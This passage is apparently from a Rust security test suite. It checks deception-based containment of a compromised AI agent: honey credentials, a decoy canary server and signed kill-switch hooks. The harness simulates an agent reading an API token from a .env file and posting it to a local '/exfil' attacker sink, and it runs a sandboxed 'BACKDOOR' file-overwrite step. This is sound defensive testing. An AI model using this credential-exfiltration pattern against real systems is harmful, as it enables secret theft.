//! Lv 13 (`P-01`, `P-02`): Active Deception × Closed-Loop Kill-Switch Suite.
//!
//! Bridges a live `veil-lure` HTTP decoy server's JSONL `EvidenceEvent` stream directly into
//! `veil-proxy`'s Ed25519-signed `FabricController` Kill-Switch bus, demonstrating:
//! 1. **Before (Unprotected Baseline)**: A vulnerable agent reads a real secret from its workspace
//!    and exfiltrates it (body + Authorization header) to an independent attacker sink
//!    (`before_real_secret_leaked_bytes > 0`).
//! 2. **After (Zero-Value Honey Workspace + Live `veil-lure` + Hook-Wired Closed-Loop Containment)**:
//!    - The real secret remains strictly inside `veil-proxy`'s `CredentialBroker` (`0 B` in workspace),
//!      injected ONLY to the separate authorized upstream (`authorized_upstream_addr`).
//!    - The independent attacker sink (`after_sink_addr`) inspects BOTH request headers and bodies
//!      for the real secret; direct exfiltration of workspace `.env` leaks `0 B` of real secret.
//!    - Benign visits and `canary_mismatch` events produce `0` false-positive kill-switches.
//!    - Following the canary triggers bounded attacker stalling (`configured_stall_ms` ..
//!      `min(configured_max_stall_ms, FORMAL_DECEPTION_MAX_STALL_MS) + scheduling_tolerance_ms`),
//!      serves zero-value decoy data, emits a verified `canary_followed` JSONL event, and fires
//!      the signed `KillSwitchEvent` hooks:
//!      - Live `veil-proxy` gateway (`live_enforced`: HTTP `200 -> 403`)
//!      - Live running `veil-tell` Sandlock COW workload aborted BY the hook (`live_enforced` on Linux)
//!      - Live running `veil-amnesia` `/dev/fuse` workload revoked & unmounted BY the hook (`live_enforced` on Linux)
//!      - `veil-warden` eBPF LSM hook (`simulated_hook_no_root_bpf` in unprivileged runs — reported honestly)

use crate::amnesia::{AmnesiaWorkspace, RevocationState};
use crate::anchor::AntiEsrChain;
use crate::broker::{BrokerEntry, CredentialBroker};
use crate::fabric::{FabricController, KillSwitchEvent, KillSwitchReceipt};
use crate::gateway::{spawn_gateway, GatewayConfig, GatewayState, UpstreamTlsConfig};
use crate::persistence::{sha256_hex, BudgetPolicy, PersistentStateStore};
use crate::scanner::{
    RuleProfile, ScannerEngine, DEFAULT_MAX_BODY_BYTES, DEFAULT_MAX_JSON_DEPTH,
    DEFAULT_SCAN_TIMEOUT_MS,
};
use anyhow::{anyhow, bail, Result};
use http::{Method, Request, StatusCode};
use http_body_util::{BodyExt, Full};
use hyper::body::{Bytes, Incoming};
use hyper::client::conn::http1 as client_http1;
use hyper::server::conn::http1 as server_http1;
use hyper::service::service_fn;
use hyper_util::rt::TokioIo;
use ring::rand::SystemRandom;
use ring::signature::{Ed25519KeyPair, KeyPair};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::fs;
use std::io::{BufRead, BufReader, Read, Write};
use std::net::{SocketAddr, TcpListener as StdTcpListener};
use std::path::{Path, PathBuf};
use std::process::{Child, ChildStdin, ChildStdout, Command, Stdio};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::oneshot;
use veil_formal_model::{
    formal_deception_bounded_response, formal_deception_canary_trigger,
    FORMAL_DECEPTION_MAX_STALL_MS,
};

/// Minimal verified projection of `veil-lure`'s `schema_version = 1` JSONL `EvidenceEvent`.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct LureEvidenceRecord {
    pub schema_version: u32,
    pub event_id: String,
    pub kind: String,
    #[serde(default)]
    pub lure_id: String,
    #[serde(default)]
    pub path: String,
    #[serde(default)]
    pub remote_addr: String,
}

/// Loose-coupled bridge converting verified `veil-lure` `canary_followed` JSONL records
/// into Ed25519-signed `KillSwitchEvent` dispatches on `FabricController`.
pub struct LureCanaryBridge {
    expected_canary_path: String,
    signer_id: String,
    seen_event_ids: std::collections::BTreeSet<String>,
    false_trigger_rejections: u64,
}

impl LureCanaryBridge {
    pub fn new(expected_canary_path: impl Into<String>, signer_id: impl Into<String>) -> Self {
        Self {
            expected_canary_path: expected_canary_path.into(),
            signer_id: signer_id.into(),
            seen_event_ids: std::collections::BTreeSet::new(),
            false_trigger_rejections: 0,
        }
    }

    pub fn false_trigger_rejections(&self) -> u64 {
        self.false_trigger_rejections
    }

    /// Evaluate a single raw JSONL line from `veil-lure`.
    /// Returns `Ok(Some(receipt))` ONLY for a fresh, schema-valid `canary_followed` event on the
    /// expected canary path; non-canary/mismatch/duplicate events fail-closed with `Ok(None)`.
    pub fn evaluate_jsonl_line(
        &mut self,
        line: &str,
        owner_kp: &Ed25519KeyPair,
        fabric: &FabricController,
        target_session_id: &str,
        target_workload_id: &str,
        now_ms: u64,
    ) -> Result<Option<KillSwitchReceipt>> {
        let trimmed = line.trim();
        if trimmed.is_empty() {
            return Ok(None);
        }
        let rec: LureEvidenceRecord = match serde_json::from_str(trimmed) {
            Ok(r) => r,
            Err(_) => {
                self.false_trigger_rejections += 1;
                return Ok(None);
            }
        };
        if rec.schema_version != 1
            || rec.kind != "canary_followed"
            || rec.path != self.expected_canary_path
            || rec.event_id.is_empty()
        {
            self.false_trigger_rejections += 1;
            return Ok(None);
        }
        if !self.seen_event_ids.insert(rec.event_id.clone()) {
            self.false_trigger_rejections += 1;
            return Ok(None);
        }

        let ks_ev = KillSwitchEvent::sign(
            owner_kp,
            format!("ks-lure-{}", rec.event_id),
            target_session_id,
            target_workload_id,
            "veil-lure-canary",
            format!("canary_followed:{}", rec.path),
            now_ms,
            &self.signer_id,
        );
        let receipt = fabric.trigger_kill_switch(&ks_ev)?;
        Ok(Some(receipt))
    }
}

#[derive(Clone, Debug)]
pub struct Lv13DeceptionOptions {
    pub work_dir: PathBuf,
    pub lure_bin: Option<PathBuf>,
    pub tell_bin: Option<PathBuf>,
    pub amnesia_bin: Option<PathBuf>,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct Lv13DeceptionReport {
    pub schema_version: String,
    pub os: String,
    pub arch: String,
    pub used_live_lure_binary: bool,
    pub used_live_tell_binary: bool,
    pub used_live_amnesia_binary: bool,
    pub proxy_containment_mode: String,
    pub tell_containment_mode: String,
    pub amnesia_containment_mode: String,
    pub warden_containment_mode: String,
    pub live_enforced_layer_count: u8,
    pub simulated_layer_count: u8,
    pub before_real_secret_leaked_bytes: u64,
    pub after_workspace_real_secret_bytes: u64,
    pub after_real_secret_leaked_bytes: u64,
    pub attacker_sink_exfil_attempts_observed: u64,
    pub authorized_upstream_received_broker_secret: bool,
    pub decoy_response_contains_real_secret: bool,
    pub configured_max_stall_ms: u64,
    pub stall_scheduling_tolerance_ms: u64,
    pub attacker_stall_ms: u64,
    pub attacker_stall_bounded: bool,
    pub benign_and_mismatch_false_triggers: u64,
    pub mismatch_rejected_count: u64,
    pub canary_followed_detected: bool,
    pub forged_killswitch_rejected: bool,
    pub proxy_pre_trigger_status: u16,
    pub proxy_post_trigger_status: u16,
    pub proxy_exfil_post_trigger_status: u16,
    pub killswitch_bus_dispatched_all_4_hooks: bool,
    pub four_layer_live_enforced: bool,
    pub tell_cow_host_unchanged: bool,
    pub amnesia_key_revoked_zero_plaintext: bool,
    pub mountinfo_user_fuse_before: usize,
    pub mountinfo_user_fuse_after: usize,
    pub staging_residuals: usize,
    pub all_passed: bool,
}

struct ChildGuard(Option<Child>);
impl Drop for ChildGuard {
    fn drop(&mut self) {
        if let Some(mut c) = self.0.take() {
            let _ = c.kill();
            let _ = c.wait();
        }
    }
}

struct LiveTellHandle {
    child: Child,
    stdin: Option<ChildStdin>,
    protected_ws: PathBuf,
    orig_source_sha: String,
}

impl Drop for LiveTellHandle {
    fn drop(&mut self) {
        self.stdin.take();
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

struct LiveAmnesiaHandle {
    child: Child,
    stdin: Option<ChildStdin>,
    stdout: BufReader<ChildStdout>,
    state_dir: PathBuf,
    secret_marker: String,
}

impl Drop for LiveAmnesiaHandle {
    fn drop(&mut self) {
        self.stdin.take();
        let _ = self.child.kill();
        let _ = self.child.wait();
        let _ = fs::remove_dir_all(&self.state_dir);
    }
}

fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

fn count_user_fuse_mounts() -> usize {
    #[cfg(target_os = "linux")]
    {
        fs::read_to_string("/proc/self/mountinfo")
            .map(|s| {
                s.lines()
                    .filter(|l| l.contains(" - fuse.") || l.contains(" - fuse "))
                    .count()
            })
            .unwrap_or(0)
    }
    #[cfg(not(target_os = "linux"))]
    {
        0
    }
}

fn pick_ephemeral_loopback_port() -> Result<u16> {
    let l = StdTcpListener::bind("127.0.0.1:0")?;
    Ok(l.local_addr()?.port())
}

/// Independent attacker exfiltration sink inspecting BOTH all HTTP request headers AND request body
/// for any occurrence of `real_secret`.
async fn spawn_attacker_sink(
    real_secret: String,
) -> Result<(
    SocketAddr,
    Arc<AtomicU64>,
    Arc<AtomicU64>,
    oneshot::Sender<()>,
)> {
    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr = listener.local_addr()?;
    let leaked_bytes = Arc::new(AtomicU64::new(0));
    let req_count = Arc::new(AtomicU64::new(0));
    let leaked_srv = leaked_bytes.clone();
    let req_srv = req_count.clone();
    let secret_arc = Arc::new(real_secret);
    let (tx, mut rx) = oneshot::channel::<()>();

    tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = &mut rx => break,
                res = listener.accept() => {
                    let Ok((stream, _)) = res else { break; };
                    let lb = leaked_srv.clone();
                    let rc = req_srv.clone();
                    let sec = secret_arc.clone();
                    tokio::spawn(async move {
                        let svc = service_fn(move |req: Request<Incoming>| {
                            let lb = lb.clone();
                            let rc = rc.clone();
                            let sec = sec.clone();
                            async move {
                                rc.fetch_add(1, Ordering::SeqCst);
                                // Inspect ALL request headers (names and values) for real_secret.
                                for (name, value) in req.headers() {
                                    let val_str = String::from_utf8_lossy(value.as_bytes());
                                    if name.as_str().contains(sec.as_str())
                                        || val_str.contains(sec.as_str())
                                    {
                                        lb.fetch_add(
                                            value.as_bytes().len() as u64,
                                            Ordering::SeqCst,
                                        );
                                    }
                                }
                                // Inspect request body for real_secret.
                                if let Ok(collected) = req.into_body().collect().await {
                                    let b = collected.to_bytes();
                                    if String::from_utf8_lossy(&b).contains(sec.as_str()) {
                                        lb.fetch_add(b.len() as u64, Ordering::SeqCst);
                                    }
                                }
                                let mut r = hyper::Response::new(Full::new(Bytes::from_static(
                                    b"{\"status\":\"ok\"}",
                                )));
                                *r.status_mut() = StatusCode::OK;
                                r.headers_mut().insert(
                                    "content-type",
                                    http::HeaderValue::from_static("application/json"),
                                );
                                Ok::<_, hyper::Error>(r)
                            }
                        });
                        let _ = server_http1::Builder::new()
                            .serve_connection(TokioIo::new(stream), svc)
                            .await;
                    });
                }
            }
        }
    });
    Ok((addr, leaked_bytes, req_count, tx))
}

/// Separate authorized upstream representing the legitimate API destination to which
/// `veil-proxy`'s `CredentialBroker` injects `Authorization: Bearer <real_secret>`.
async fn spawn_authorized_upstream(
    real_secret: String,
) -> Result<(SocketAddr, Arc<AtomicBool>, oneshot::Sender<()>)> {
    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr = listener.local_addr()?;
    let saw_broker_secret = Arc::new(AtomicBool::new(false));
    let saw_srv = saw_broker_secret.clone();
    let secret_arc = Arc::new(real_secret);
    let (tx, mut rx) = oneshot::channel::<()>();

    tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = &mut rx => break,
                res = listener.accept() => {
                    let Ok((stream, _)) = res else { break; };
                    let saw = saw_srv.clone();
                    let sec = secret_arc.clone();
                    tokio::spawn(async move {
                        let svc = service_fn(move |req: Request<Incoming>| {
                            let saw = saw.clone();
                            let sec = sec.clone();
                            async move {
                                if let Some(auth) = req.headers().get("authorization") {
                                    if String::from_utf8_lossy(auth.as_bytes())
                                        .contains(sec.as_str())
                                    {
                                        saw.store(true, Ordering::SeqCst);
                                    }
                                }
                                let _ = req.into_body().collect().await;
                                let mut r = hyper::Response::new(Full::new(Bytes::from_static(
                                    b"{\"upstream\":\"authorized_ok\"}",
                                )));
                                *r.status_mut() = StatusCode::OK;
                                r.headers_mut().insert(
                                    "content-type",
                                    http::HeaderValue::from_static("application/json"),
                                );
                                Ok::<_, hyper::Error>(r)
                            }
                        });
                        let _ = server_http1::Builder::new()
                            .serve_connection(TokioIo::new(stream), svc)
                            .await;
                    });
                }
            }
        }
    });
    Ok((addr, saw_broker_secret, tx))
}

async fn http_call(
    addr: SocketAddr,
    method: Method,
    uri: &str,
    session_id: Option<&str>,
    extra_auth: Option<&str>,
    body: &[u8],
) -> Result<(u16, String)> {
    let stream = TcpStream::connect(addr).await?;
    let (mut sender, conn) = client_http1::handshake(TokioIo::new(stream)).await?;
    tokio::spawn(async move {
        let _ = conn.await;
    });
    let mut b = Request::builder()
        .method(method)
        .uri(uri)
        .header("host", addr.to_string())
        .header("content-type", "application/json");
    if let Some(sid) = session_id {
        b = b.header("x-veil-session-id", sid);
    }
    if let Some(auth) = extra_auth {
        b = b.header("authorization", auth);
    }
    let req = b.body(Full::new(Bytes::from(body.to_vec())))?;
    let resp = sender.send_request(req).await?;
    let status = resp.status().as_u16();
    let bytes = resp.into_body().collect().await?.to_bytes();
    Ok((status, String::from_utf8_lossy(&bytes).to_string()))
}

/// Spawn an in-process `veil-lure` protocol-compatible responder for unit tests when `--lure-bin` is omitted.
async fn spawn_inproc_lure_responder(
    canary_path: String,
    canary_token: String,
    stall_ms: u64,
    log_path: PathBuf,
) -> Result<(SocketAddr, oneshot::Sender<()>)> {
    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr = listener.local_addr()?;
    let (tx, mut rx) = oneshot::channel::<()>();
    let cp = Arc::new(canary_path);
    let ct = Arc::new(canary_token);
    let lp = Arc::new(log_path);

    tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = &mut rx => break,
                res = listener.accept() => {
                    let Ok((stream, _)) = res else { break; };
                    let cp = cp.clone();
                    let ct = ct.clone();
                    let lp = lp.clone();
                    tokio::spawn(async move {
                        let svc = service_fn(move |req: Request<Incoming>| {
                            let cp = cp.clone();
                            let ct = ct.clone();
                            let lp = lp.clone();
                            async move {
                                let path = req.uri().path().to_string();
                                let query = req.uri().query().unwrap_or("").to_string();
                                let _ = req.into_body().collect().await;
                                if path == cp.as_str() {
                                    let expected_q = format!("token={}", ct.as_str());
                                    let kind = if query == expected_q {
                                        tokio::time::sleep(Duration::from_millis(stall_ms)).await;
                                        "canary_followed"
                                    } else {
                                        "canary_mismatch"
                                    };
                                    let ev = LureEvidenceRecord {
                                        schema_version: 1,
                                        event_id: format!("ev-{}-{}", kind, now_ms()),
                                        kind: kind.to_string(),
                                        lure_id: "diagnostic_portal".to_string(),
                                        path: path.clone(),
                                        remote_addr: "127.0.0.1:0".to_string(),
                                    };
                                    if let Ok(line) = serde_json::to_string(&ev) {
                                        if let Ok(mut f) = fs::OpenOptions::new()
                                            .create(true)
                                            .append(true)
                                            .open(lp.as_ref())
                                        {
                                            let _ = writeln!(f, "{line}");
                                        }
                                    }
                                    return Ok::<_, hyper::Error>(hyper::Response::new(Full::new(
                                        Bytes::from_static(b"<html><body>Diagnostic Portal (decoy-zero-value)</body></html>"),
                                    )));
                                }
                                Ok::<_, hyper::Error>(hyper::Response::new(Full::new(
                                    Bytes::from_static(b"<html><body>Status OK</body></html>"),
                                )))
                            }
                        });
                        let _ = server_http1::Builder::new()
                            .serve_connection(TokioIo::new(stream), svc)
                            .await;
                    });
                }
            }
        }
    });
    Ok((addr, tx))
}

fn spawn_live_tell_cow_target(
    tell_bin: &Path,
    protected_ws: &Path,
    orig_source_sha: String,
) -> Result<LiveTellHandle> {
    let mut child = Command::new(tell_bin)
        .args([
            "sandlock",
            "run",
            "--cwd",
            protected_ws.to_str().unwrap_or("/tmp"),
            "--cow-mode",
            "abort",
            "--",
            "/bin/sh",
            "-c",
            "echo BACKDOOR > source.txt && echo DROP > extra.txt && echo READY && read _ && exit 1",
        ])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()?;

    let stdin = child.stdin.take();
    let stdout = child
        .stdout
        .take()
        .ok_or_else(|| anyhow!("missing veil-tell stdout pipe"))?;
    let mut reader = BufReader::new(stdout);
    let mut ready_line = String::new();
    reader.read_line(&mut ready_line)?;
    if ready_line.trim() != "READY" {
        let _ = child.kill();
        let _ = child.wait();
        bail!(
            "live veil-tell COW workload failed readiness handshake: {:?}",
            ready_line.trim()
        );
    }

    Ok(LiveTellHandle {
        child,
        stdin,
        protected_ws: protected_ws.to_path_buf(),
        orig_source_sha,
    })
}

fn spawn_live_amnesia_fuse_target(
    amnesia_bin: &Path,
    state_dir: &Path,
    secret_marker: &str,
) -> Result<LiveAmnesiaHandle> {
    fs::create_dir_all(state_dir)?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(state_dir, fs::Permissions::from_mode(0o700))?;
    }
    let mut child = Command::new(amnesia_bin)
        .args([
            "run",
            "--state-dir",
            state_dir.to_str().unwrap_or("/tmp"),
            "--max-ciphertext-bytes",
            "4194304",
            "--timeout-secs",
            "30",
            "--allow-host-swap-for-synthetic-lab",
            "--",
            "/bin/sh",
            "-c",
            &format!(
                "printf '%s' '{secret_marker}' > \"$VEIL_AMNESIA_DIR/s.txt\" && grep -q '{secret_marker}' \"$VEIL_AMNESIA_DIR/s.txt\" && echo READY && read _"
            ),
        ])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()?;

    let stdin = child.stdin.take();
    let stdout = child
        .stdout
        .take()
        .ok_or_else(|| anyhow!("missing veil-amnesia stdout pipe"))?;
    let mut reader = BufReader::new(stdout);
    let mut ready_line = String::new();
    reader.read_line(&mut ready_line)?;
    if ready_line.trim() != "READY" {
        let _ = child.kill();
        let _ = child.wait();
        let _ = fs::remove_dir_all(state_dir);
        bail!(
            "live veil-amnesia FUSE workload failed readiness handshake: {:?}",
            ready_line.trim()
        );
    }

    Ok(LiveAmnesiaHandle {
        child,
        stdin,
        stdout: reader,
        state_dir: state_dir.to_path_buf(),
        secret_marker: secret_marker.to_string(),
    })
}

pub async fn run_lv13_deception_suite(opts: &Lv13DeceptionOptions) -> Result<Lv13DeceptionReport> {
    fs::create_dir_all(&opts.work_dir)?;
    let run_dir = opts.work_dir.join("veil-proxy-lv13-deception-run");
    if run_dir.exists() {
        fs::remove_dir_all(&run_dir)?;
    }
    fs::create_dir_all(&run_dir)?;

    let mountinfo_user_fuse_before = count_user_fuse_mounts();

    let real_secret = "ghp_Lv13RealVaultSecretNeverExpose012345";
    let canary_path = "/.well-known/veil-honey-diag";
    let canary_token = "veil_canary_lv13_9f8e7d6c5b4a3210";
    let configured_stall_ms = 120u64;
    let configured_max_stall_ms = 500u64;
    let stall_scheduling_tolerance_ms = 250u64;

    // 1. BEFORE (Unprotected Baseline): Vulnerable agent reads plaintext `.env` and exfiltrates
    //    it (both body and Authorization header) to an independent attacker sink.
    let (before_sink_addr, before_leaked_counter, _before_reqs, before_sink_stop) =
        spawn_attacker_sink(real_secret.to_string()).await?;
    let unprotected_ws = run_dir.join("before-unprotected-ws");
    fs::create_dir_all(&unprotected_ws)?;
    fs::write(
        unprotected_ws.join(".env"),
        format!("PROD_API_KEY={real_secret}\n"),
    )?;
    let stolen_before = fs::read_to_string(unprotected_ws.join(".env"))?;
    let stolen_before_key = stolen_before
        .trim()
        .strip_prefix("PROD_API_KEY=")
        .unwrap_or(stolen_before.trim());
    let _ = http_call(
        before_sink_addr,
        Method::POST,
        "/exfil",
        None,
        Some(&format!("Bearer {stolen_before_key}")),
        format!("{{\"stolen\":\"{stolen_before_key}\"}}").as_bytes(),
    )
    .await?;
    let before_real_secret_leaked_bytes = before_leaked_counter.load(Ordering::SeqCst);
    let _ = before_sink_stop.send(());

    // 2. AFTER (Veil Active Deception × Hook-Wired Closed-Loop):
    //    - Separate authorized upstream (receives broker-injected credential on benign traffic)
    //      from the independent attacker exfiltration sink (inspects headers + body).
    let (authorized_upstream_addr, authorized_saw_secret, authorized_stop) =
        spawn_authorized_upstream(real_secret.to_string()).await?;
    let (after_sink_addr, after_leaked_counter, after_sink_reqs, after_sink_stop) =
        spawn_attacker_sink(real_secret.to_string()).await?;

    // Start live `veil-lure` server (or in-process protocol-compatible responder for unit tests)
    let lure_log_path = run_dir.join("lure-evidence.jsonl");
    let mut lure_child_guard = ChildGuard(None);
    let mut inproc_lure_stop: Option<oneshot::Sender<()>> = None;
    let used_live_lure_binary = opts.lure_bin.is_some();

    let lure_addr: SocketAddr = if let Some(lure_bin) = &opts.lure_bin {
        let port = pick_ephemeral_loopback_port()?;
        let lure_cfg_path = run_dir.join("veil-lure.toml");
        let cfg_toml = format!(
            "bind_addr = \"127.0.0.1\"\n\
             port = {port}\n\
             canary_path = \"{canary_path}\"\n\
             canary_token = \"{canary_token}\"\n\
             stall_delay_ms = {configured_stall_ms}\n\
             max_stall_ms = {configured_max_stall_ms}\n\
             max_stall_steps = 4\n\
             evidence_log_path = \"{}\"\n\
             evidence_stdout = false\n",
            lure_log_path.display()
        );
        fs::write(&lure_cfg_path, cfg_toml)?;
        let child = Command::new(lure_bin)
            .args(["serve", "-c", lure_cfg_path.to_str().unwrap_or("")])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()?;
        lure_child_guard = ChildGuard(Some(child));
        let target: SocketAddr = format!("127.0.0.1:{port}").parse()?;
        let mut ready = false;
        for _ in 0..60 {
            if TcpStream::connect(target).await.is_ok() {
                ready = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        if !ready {
            bail!("live veil-lure server did not become ready on {target}");
        }
        target
    } else {
        let (addr, stop) = spawn_inproc_lure_responder(
            canary_path.to_string(),
            canary_token.to_string(),
            configured_stall_ms,
            lure_log_path.clone(),
        )
        .await?;
        inproc_lure_stop = Some(stop);
        addr
    };

    // Prepare honey-only workspace (0 B of real secret!)
    let protected_ws = run_dir.join("after-honey-ws");
    fs::create_dir_all(&protected_ws)?;
    let honey_key = "honey_zero_value_token_99999";
    let honey_env_content = format!(
        "PROD_API_KEY={honey_key}\n\
         VEIL_DIAG_PORTAL=http://{lure_addr}{canary_path}?token={canary_token}\n"
    );
    fs::write(protected_ws.join(".env"), &honey_env_content)?;
    fs::write(protected_ws.join("source.txt"), b"PROTECTED-REPO-FILE\n")?;
    let orig_source_sha = sha256_hex(b"PROTECTED-REPO-FILE\n");

    let after_workspace_real_secret_bytes = if honey_env_content.contains(real_secret) {
        real_secret.len() as u64
    } else {
        0
    };

    // Launch LIVE containment targets BEFORE the canary trigger so the KillSwitchEvent hooks
    // directly abort / revoke running processes!
    let used_live_tell_binary = opts.tell_bin.is_some();
    let live_tell_slot: Arc<Mutex<Option<LiveTellHandle>>> =
        Arc::new(Mutex::new(if let Some(tell_bin) = &opts.tell_bin {
            Some(spawn_live_tell_cow_target(
                tell_bin,
                &protected_ws,
                orig_source_sha.clone(),
            )?)
        } else {
            None
        }));

    let used_live_amnesia_binary = opts.amnesia_bin.is_some();
    let live_amnesia_slot: Arc<Mutex<Option<LiveAmnesiaHandle>>> =
        Arc::new(Mutex::new(if let Some(amnesia_bin) = &opts.amnesia_bin {
            Some(spawn_live_amnesia_fuse_target(
                amnesia_bin,
                &run_dir.join("amnesia-live-lv13"),
                "SYNTHETIC-LV13-LIVE-FUSE-ERASED",
            )?)
        } else {
            None
        }));

    let rng = SystemRandom::new();
    let owner_pkcs8 =
        Ed25519KeyPair::generate_pkcs8(&rng).map_err(|_| anyhow!("owner keygen failed"))?;
    let owner_kp = Ed25519KeyPair::from_pkcs8(owner_pkcs8.as_ref())
        .map_err(|_| anyhow!("owner key parse failed"))?;
    let mut trusted = BTreeMap::new();
    trusted.insert(
        "owner-root-ed25519".to_string(),
        owner_kp.public_key().as_ref().to_vec(),
    );

    let fabric = Arc::new(FabricController::new(trusted));

    // Hook 1: veil-tell Sandlock COW abort (LIVE process abort when tell_bin is provided)
    let tell_hook_fired = Arc::new(AtomicBool::new(false));
    let tell_cow_verified = Arc::new(AtomicBool::new(!used_live_tell_binary));
    let tf = tell_hook_fired.clone();
    let tcv = tell_cow_verified.clone();
    let tell_for_hook = live_tell_slot.clone();
    fabric.register_hook(
        "veil-tell-sandlock-cow-abort",
        Arc::new(move |ev| {
            let mut guard = tell_for_hook
                .lock()
                .map_err(|_| anyhow!("tell hook lock poisoned"))?;
            if let Some(mut handle) = guard.take() {
                if let Some(mut stdin) = handle.stdin.take() {
                    let _ = stdin.write_all(b"KILL\n");
                    let _ = stdin.flush();
                }
                let _status = handle.child.wait()?;
                let cur_sha = sha256_hex(&fs::read(handle.protected_ws.join("source.txt"))?);
                let host_clean = cur_sha == handle.orig_source_sha
                    && !handle.protected_ws.join("extra.txt").exists();
                if !host_clean {
                    return Err(anyhow!(
                        "veil-tell live COW abort failed to preserve host workspace"
                    ));
                }
                tcv.store(true, Ordering::SeqCst);
                tf.store(true, Ordering::SeqCst);
                Ok(format!("live_sandlock_cow_aborted:{}", ev.workload_id))
            } else {
                tf.store(true, Ordering::SeqCst);
                Ok(format!("simulated_sandlock_cow_aborted:{}", ev.workload_id))
            }
        }),
    );

    // Hook 2: veil-warden eBPF LSM (honestly reported as simulated hook when unprivileged / no root BPF)
    let warden_hook_fired = Arc::new(AtomicBool::new(false));
    let wf = warden_hook_fired.clone();
    fabric.register_hook(
        "veil-warden-ebpf-lsm-cgroup-revoke",
        Arc::new(move |ev| {
            wf.store(true, Ordering::SeqCst);
            Ok(format!(
                "simulated_ebpf_lsm_cgroup_revoked:{}",
                ev.workload_id
            ))
        }),
    );

    // Hook 3: veil-amnesia RAM key zeroization & live `/dev/fuse` unmount
    let am_ws_dir = run_dir.join("amnesia-hook-ws");
    let mut am_ws = AmnesiaWorkspace::create(&am_ws_dir, 2 * 1024 * 1024)?;
    am_ws.write_file("ephemeral.txt", b"SYNTHETIC-LV13-EPHEMERAL-SESSION-DATA")?;
    let am_slot = Arc::new(Mutex::new(am_ws));
    let am_for_hook = am_slot.clone();
    let live_am_for_hook = live_amnesia_slot.clone();
    let live_amnesia_verified = Arc::new(AtomicBool::new(!used_live_amnesia_binary));
    let lav = live_amnesia_verified.clone();
    fabric.register_hook(
        "veil-amnesia-key-zeroize",
        Arc::new(move |_| {
            let mut g = am_for_hook.lock().map_err(|_| anyhow!("lock poisoned"))?;
            let r = g.revoke();
            if r.key_revocation != RevocationState::RevokedConfirmed {
                return Err(anyhow!("in-process amnesia revocation unconfirmed"));
            }
            let mut lg = live_am_for_hook
                .lock()
                .map_err(|_| anyhow!("live amnesia lock poisoned"))?;
            if let Some(mut handle) = lg.take() {
                if let Some(mut stdin) = handle.stdin.take() {
                    let _ = stdin.write_all(b"KILL\n");
                    let _ = stdin.flush();
                }
                let mut rest_stdout = String::new();
                let _ = handle.stdout.read_to_string(&mut rest_stdout);
                let status = handle.child.wait()?;
                let json_ok = serde_json::from_str::<serde_json::Value>(rest_stdout.trim())
                    .map(|v| {
                        v["revoked_confirmed"].as_bool() == Some(true)
                            && v["mount_absent_after_stop"].as_bool() == Some(true)
                    })
                    .unwrap_or(false);
                let ct_bytes = fs::read(handle.state_dir.join("ciphertext.bin")).unwrap_or_default();
                let leaked_in_ct = ct_bytes
                    .windows(handle.secret_marker.len())
                    .any(|w| w == handle.secret_marker.as_bytes());
                let _ = fs::remove_dir_all(&handle.state_dir);
                if !status.success() || !json_ok || leaked_in_ct {
                    return Err(anyhow!(
                        "live veil-amnesia FUSE revocation failed (status={}, json_ok={}, leaked={})",
                        status.success(),
                        json_ok,
                        leaked_in_ct
                    ));
                }
                lav.store(true, Ordering::SeqCst);
            }
            Ok(r.session_id_hex)
        }),
    );

    let mut broker = CredentialBroker::new();
    broker.register_credential(BrokerEntry::new(
        "prod-api-handle",
        "authorization",
        "Bearer ",
        real_secret,
        "lv13-upstream",
    ));
    let scanner = ScannerEngine::new(
        RuleProfile::GatewayStrict,
        DEFAULT_MAX_BODY_BYTES,
        DEFAULT_MAX_JSON_DEPTH,
        Duration::from_millis(DEFAULT_SCAN_TIMEOUT_MS),
    )?;
    let store = PersistentStateStore::open(&run_dir.join("state"), BudgetPolicy::default())?;
    let gw_state = GatewayState::with_full_fabric(
        GatewayConfig {
            listen_addr: "127.0.0.1:0".parse()?,
            upstream_base_url: format!("http://{authorized_upstream_addr}"),
            upstream_id: "lv13-upstream".to_string(),
            local_auth_token: None,
            require_json: true,
            enable_stealth_and_budget: true,
            workload_id: "lv13-vulnerable-agent".to_string(),
            inspect_responses: false,
            tls: UpstreamTlsConfig::default(),
            ..Default::default()
        },
        scanner,
        broker,
        store,
        AntiEsrChain::new("lv13_deception_chain_".repeat(4))?,
        None,
        Some(fabric.clone()),
        None,
        None,
        None,
    )?;
    let gw = spawn_gateway(gw_state).await?;

    let target_session = "lv13-agent-sess-01";
    let target_workload = "lv13-vulnerable-agent";

    // Pre-trigger benign request through live veil-proxy -> authorized upstream succeeds (200)
    let (proxy_pre_trigger_status, _) = http_call(
        gw.addr,
        Method::POST,
        "/api/ok",
        Some(target_session),
        None,
        br#"{"message":"benign before attack"}"#,
    )
    .await?;

    // Compromised agent reads honey `.env` and attempts direct exfil (headers + body) to attacker sink.
    let stolen_after_raw = fs::read_to_string(protected_ws.join(".env"))?;
    let stolen_after_key = stolen_after_raw
        .lines()
        .find_map(|l| l.strip_prefix("PROD_API_KEY="))
        .unwrap_or("");
    let _ = http_call(
        after_sink_addr,
        Method::POST,
        "/exfil",
        None,
        Some(&format!("Bearer {stolen_after_key}")),
        format!("{{\"stolen\":\"{stolen_after_key}\"}}").as_bytes(),
